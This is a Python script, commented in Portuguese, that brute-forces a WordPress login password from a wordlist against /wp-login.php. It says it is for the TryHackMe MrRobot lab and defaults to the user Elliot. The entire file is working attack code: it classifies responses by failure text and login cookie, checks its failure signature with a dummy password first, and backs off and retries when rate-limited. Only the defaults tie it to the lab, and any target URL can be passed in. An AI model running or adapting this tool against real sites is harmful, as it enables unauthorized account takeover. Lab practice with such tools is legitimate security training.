#!/usr/bin/env python3
"""
Password spray contra /wp-login.php (lab TryHackMe MrRobot).

Metodologia: cada resposta e classificada por assinatura.
  200 + FAIL_SIGNATURE        -> senha incorreta (comportamento conhecido), continua.
  302 + cookie wordpress_logged_in_ -> SUCESSO, para.
  qualquer outra resposta     -> ANOMALIA, para para inspecao manual
                                 (429, bloqueio, captcha, usuario invalido...).

Controle antes do lote: uma senha sabidamente falsa DEVE retornar a assinatura
de falha; se nao retornar, o script aborta sem gastar a wordlist.
"""

import argparse
import sys
import time

import requests

# ---------------------------------------------------------------- signatures
FAIL_SIGNATURE = "The password you entered for the username"
INVALID_USER_SIGNATURE = "Invalid username"
SUCCESS_COOKIE_PREFIX = "wordpress_logged_in_"
RETRYABLE_STATUS = 429
RETRY_BACKOFF = 30          # segundos padrao quando nao ha Retry-After
MAX_NET_RETRIES = 3         # erros de rede por senha antes de desistir


def parse_args():
    p = argparse.ArgumentParser(description="WordPress password spray (lab autorizado)")
    p.add_argument("--target", default="http://10.64.149.52", help="base URL")
    p.add_argument("--user", default="Elliot", help="usuario confirmado no wp-login")
    p.add_argument("--wordlist", default="fsocity.unique.dic", help="wordlist deduplicada")
    p.add_argument("--delay", type=float, default=0.25, help="pausa entre tentativas (s)")
    p.add_argument("--start", type=int, default=0, help="pula as N primeiras linhas (resume)")
    p.add_argument("--control", action="store_true", help="executa apenas o teste de controle")
    p.add_argument("--show-every", type=int, default=200, help="progresso a cada N tentativas")
    return p.parse_args()


def build_session(target: str) -> requests.Session:
    s = requests.Session()
    s.headers.update(
        {
            "User-Agent": (
                "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
                "(KHTML, like Gecko) Chrome/151.0.0.0 Safari/537.36"
            ),
            "Origin": target,
            "Referer": target + "/wp-login.php",
            "Accept-Language": "en-US,en;q=0.9",
        }
    )
    # wp-login exige o test cookie quando o form envia testcookie=1
    s.cookies.set("wordpress_test_cookie", "WP Cookie check")
    return s


def attempt(session, target, user, pwd, timeout=15):
    """Envia uma tentativa e retorna a resposta crua."""
    data = {
        "log": user,
        "pwd": pwd,
        "wp-submit": "Log In",
        "redirect_to": target + "/wp-admin/",
        "testcookie": "1",
    }
    return session.post(target + "/wp-login.php", data=data, timeout=timeout, allow_redirects=False)


def classify(resp):
    """Retorna ('fail' | 'success' | 'anomaly', detalhe)."""
    cookies = [c.name for c in resp.cookies]
    has_success_cookie = any(c.startswith(SUCCESS_COOKIE_PREFIX) for c in cookies)
    if resp.status_code == 302 and has_success_cookie:
        return "success", "Location=%s cookies=%s" % (resp.headers.get("Location"), cookies)
    if FAIL_SIGNATURE in resp.text:
        return "fail", "len=%d" % len(resp.text)
    if resp.status_code == 429:
        return "anomaly", "429 Retry-After=%s" % resp.headers.get("Retry-After")
    if INVALID_USER_SIGNATURE in resp.text:
        return "anomaly", "resposta trocou para 'invalid username' (usuario mudou ou bloqueio)"
    return (
        "anomaly",
        "status=%d len=%d Location=%s cookies=%s corpo inicia: %r"
        % (resp.status_code, len(resp.text), resp.headers.get("Location"), cookies, resp.text[:200]),
    )


def describe_anomaly(pwd, kind, detail):
    print("\n[ANOMALIA] senha testada: %r" % pwd)
    print("  classificacao: %s" % kind)
    print("  detalhe: %s" % detail)
    print("  Acao: inspecione a resposta completa antes de continuar.")


def main():
    args = parse_args()
    session = build_session(args.target)
    t0 = time.time()

    # ---------------------------------------------------------- teste de controle
    resp = attempt(session, args.target, args.user, "__controle_invalido__")
    kind, detail = classify(resp)
    print("[CONTROLE] senha falsa -> %s (%s)" % (kind, detail))
    if kind != "fail":
        print("[ABORT] a assinatura de falha nao apareceu no controle; nao gastar a wordlist.")
        print("        Inspecione a resposta acima antes de prosseguir.")
        sys.exit(2)
    if args.control:
        return

    # ------------------------------------------------------------------- lote
    tried = 0
    skipped_decode = 0
    print("[LOTE] user=%s wordlist=%s delay=%.2fs start=%d" % (args.user, args.wordlist, args.delay, args.start))

    with open(args.wordlist, "rb") as wl:
        for idx, raw in enumerate(wl, 1):
            if idx <= args.start:
                continue
            try:
                pwd = raw.decode("utf-8").rstrip("\r\n")
            except UnicodeDecodeError:
                skipped_decode += 1
                continue
            if not pwd:
                continue

            net_retries = 0
            while True:
                try:
                    resp = attempt(session, args.target, args.user, pwd)
                except requests.RequestException as e:
                    net_retries += 1
                    if net_retries > MAX_NET_RETRIES:
                        print("\n[ABORT] erro de rede apos %d tentativas: %s" % (MAX_NET_RETRIES, e))
                        sys.exit(3)
                    print("[REDE] tentativa %d falhou (%s); aguardando %.0fs" % (net_retries, e, RETRY_BACKOFF))
                    time.sleep(RETRY_BACKOFF)
                    continue
                break

            kind, detail = classify(resp)

            if kind == "fail":
                tried += 1
                if tried % args.show_every == 0:
                    rate = tried / max(time.time() - t0, 1e-9)
                    print("[PROGRESSO] linha %d | %d tentativas | %.1f/s" % (idx, tried, rate))
                time.sleep(args.delay)
                continue

            if kind == "success":
                print("\n[SUCESSO] usuario=%s senha=%r" % (args.user, pwd))
                print("  evidencia: %s" % detail)
                return

            # anomaly
            describe_anomaly(pwd, kind, detail)
            if resp.status_code == RETRYABLE_STATUS:
                wait = float(resp.headers.get("Retry-After", RETRY_BACKOFF))
                print("  Rate limit sinalizado; respeitando %0.fs" % wait)
                time.sleep(wait)
                # retesta a MESMA senha uma vez para isolar a variavel
                resp2 = attempt(session, args.target, args.user, pwd)
                kind2, detail2 = classify(resp2)
                print("[RETESTE] mesma senha -> %s (%s)" % (kind2, detail2))
                if kind2 == "success":
                    print("\n[SUCESSO] usuario=%s senha=%r" % (args.user, pwd))
                    return
                if kind2 == "fail":
                    print("  Anomalia nao se repetiu; retomando o lote com atraso maior.")
                    args.delay = max(args.delay * 2, 1.0)
                    time.sleep(args.delay)
                    continue
                print("[ABORT] anomalia reproduzida; parar e inspecionar manualmente.")
                sys.exit(4)
            sys.exit(5)

    print("[FIM] wordlist esgotada sem sucesso. tentativas=%d linhas_ilegiveis=%d" % (tried, skipped_decode))


if __name__ == "__main__":
    main()